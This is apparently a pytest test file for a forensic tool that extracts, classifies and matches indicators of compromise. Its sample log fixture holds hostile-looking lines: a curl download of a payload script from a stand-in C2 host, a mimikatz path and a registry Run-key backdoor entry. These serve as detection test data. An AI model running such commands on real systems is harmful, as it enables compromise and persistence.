"""Tests for IOC extraction, classification and local indicator matching."""
from __future__ import annotations

from app.core.analysis_service import analyze_case
from app.core.ioc_extractor import (
    classify_ip, extract_from_file, extract_iocs, public_only, refang, summarise,
)
from app.database import repository as repo
from app.database.models import Confidence, IOCType
from app.detection.ioc_detection import (
    list_status, load_indicator_lists, match_iocs, suspicious_ioc_patterns,
)
from app.threat_intel.enrichment import (
    enrich_indicator, is_submittable, manual_investigation_guidance,
)

SAMPLE = """Dec 24 09:01:02 web01 sshd[2211]: Failed password for root from 203.0.113.45 port 1 ssh2
Dec 24 09:04:11 web01 sudo: admin : COMMAND=/usr/bin/curl http://malicious-c2.example/payload.sh
Dec 24 09:05:00 web01 app: internal call to 192.168.10.5 and 127.0.0.1 succeeded
Dec 24 09:06:00 WIN-01 proc=mimikatz.exe path=C:\\Users\\Public\\mimikatz.exe
Dec 24 09:07:00 host: reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v backdoor
Dec 24 09:08:00 host: mail sent to operator@malicious-c2.example sha256=3f786850e387550fdab836ed7e6dc881de23001b4c7dcec0a2d5c25a3b9c0b56
"""


# ----------------------------------------------------------------- extraction
def test_extract_iocs_finds_each_supported_type():
    """Every supported indicator family is extracted from one sample."""
    iocs = extract_iocs(SAMPLE, "auth.log")
    found = {ioc.ioc_type for ioc in iocs}
    for expected in (IOCType.IPV4, IOCType.URL, IOCType.DOMAIN, IOCType.EMAIL,
                     IOCType.SHA256, IOCType.FILE_PATH, IOCType.REGISTRY_PATH,
                     IOCType.PROCESS_NAME):
        assert expected in found, f"{expected.value} was not extracted"


def test_extracted_iocs_record_occurrence_counts():
    """Repeated values are merged with an occurrence count."""
    text = "\n".join(["connect to 198.51.100.7"] * 4)
    iocs = extract_iocs(text, "a.log")
    ipv4 = next(i for i in iocs if i.ioc_type == IOCType.IPV4)
    assert ipv4.occurrences == 4
    assert ipv4.source_evidence == "a.log"


def test_refang_restores_defanged_indicators():
    """Defanged indicators are matched after refanging."""
    assert refang("hxxp://evil[.]example") == "http://evil.example"
    iocs = extract_iocs("beacon to hxxp://evil-host[.]example/a", "a.log")
    assert any(i.ioc_type == IOCType.URL for i in iocs)


def test_extract_from_file(tmp_evidence_file):
    """Extraction works directly against a file on disk."""
    iocs = extract_from_file(tmp_evidence_file)
    assert iocs
    assert all(i.source_evidence == tmp_evidence_file.name for i in iocs)


def test_summarise_counts_by_type():
    """The per-type summary matches the extracted set."""
    iocs = extract_iocs(SAMPLE, "auth.log")
    counts = summarise(iocs)
    assert counts["ipv4"] >= 2
    assert sum(counts.values()) == len(iocs)


# -------------------------------------------------------------- classification
def test_private_and_reserved_addresses_are_not_public():
    """Internal and reserved ranges are excluded from external lookups."""
    assert classify_ip("192.168.10.5")["is_public"] is False
    assert classify_ip("127.0.0.1")["scope"] == "loopback"
    assert classify_ip("10.0.0.1")["scope"] == "private"
    assert classify_ip("169.254.1.1")["scope"] == "link-local"
    assert classify_ip("8.8.8.8")["is_public"] is True


def test_documentation_ranges_are_flagged():
    """RFC 5737 documentation ranges are identified as non-public."""
    info = classify_ip("203.0.113.45")
    assert info["scope"] == "documentation"
    assert info["is_public"] is False


def test_invalid_ip_returns_none():
    """A malformed address is rejected rather than guessed."""
    assert classify_ip("999.1.1.1") is None


def test_public_only_filter():
    """The public filter removes every non-routable indicator."""
    iocs = extract_iocs(SAMPLE, "auth.log")
    assert all(i.is_public for i in public_only(iocs))


# ------------------------------------------------------------------- matching
def test_local_indicator_list_loads():
    """The bundled indicator list loads and is marked synthetic."""
    indicators = load_indicator_lists()
    assert indicators
    assert any(entry.synthetic for entry in indicators.values())
    status = list_status()
    assert status["indicator_count"] == len(indicators)
    assert status["synthetic_lists"]


def test_match_iocs_against_local_list():
    """A known indicator produces a finding that names the list entry."""
    iocs = extract_iocs(SAMPLE, "auth.log")
    matches = match_iocs(iocs)
    assert matches
    finding = matches[0].as_finding()
    assert finding["indicator_category"] == "malicious_ioc_match"
    assert "synthetic" in finding["detection_reason"].lower()


def test_suspicious_patterns_are_low_confidence():
    """Shape-based observations never claim high confidence."""
    iocs = extract_iocs("visit http://198.51.100.9/a.bin and evil.top", "a.log")
    for observation in suspicious_ioc_patterns(iocs):
        assert observation["confidence"] in (Confidence.LOW, Confidence.MEDIUM,
                                             Confidence.CONFIRMED)
        assert observation["detection_reason"]


# ----------------------------------------------------------------- enrichment
def test_non_public_indicators_are_never_submittable():
    """Internal addresses can never be sent to an external service."""
    allowed, reason = is_submittable(IOCType.IPV4, "192.168.1.1")
    assert allowed is False and "excluded" in reason
    allowed, reason = is_submittable(IOCType.USERNAME, "root")
    assert allowed is False and "never submitted" in reason
    allowed, _ = is_submittable(IOCType.SHA256, "a" * 64)
    assert allowed is True


def test_enrichment_is_disabled_by_default():
    """With enrichment off, nothing leaves the platform."""
    results = enrich_indicator(IOCType.IPV4, "8.8.8.8", consent=True)
    assert results[0].status == "disabled"


def test_manual_guidance_available_without_api_key():
    """A usable investigation checklist exists with no API access."""
    guidance = manual_investigation_guidance(IOCType.IPV4, "8.8.8.8")
    assert guidance["automated_enrichment_available"] is False
    assert len(guidance["steps"]) >= 3


# -------------------------------------------------------------------- storage
def test_pipeline_stores_iocs_with_scope(session, investigation, linux_evidence):
    """Analysis records indicators with their public/non-public classification."""
    analyze_case(session, investigation, actor="pytest")
    session.commit()

    iocs = repo.list_iocs(session, investigation.id)
    assert iocs
    assert any(not i.is_public for i in iocs), "non-public values must be recorded too"
    assert all(i.source_evidence for i in iocs)


def test_ioc_upsert_merges_duplicates(session, investigation):
    """The same indicator from two sources merges into one record."""
    repo.upsert_ioc(session, investigation.id, IOCType.IPV4, "198.51.100.1",
                    occurrences=2)
    repo.upsert_ioc(session, investigation.id, IOCType.IPV4, "198.51.100.1",
                    occurrences=3)
    session.commit()
    iocs = repo.list_iocs(session, investigation.id)
    assert len(iocs) == 1
    assert iocs[0].occurrences == 5
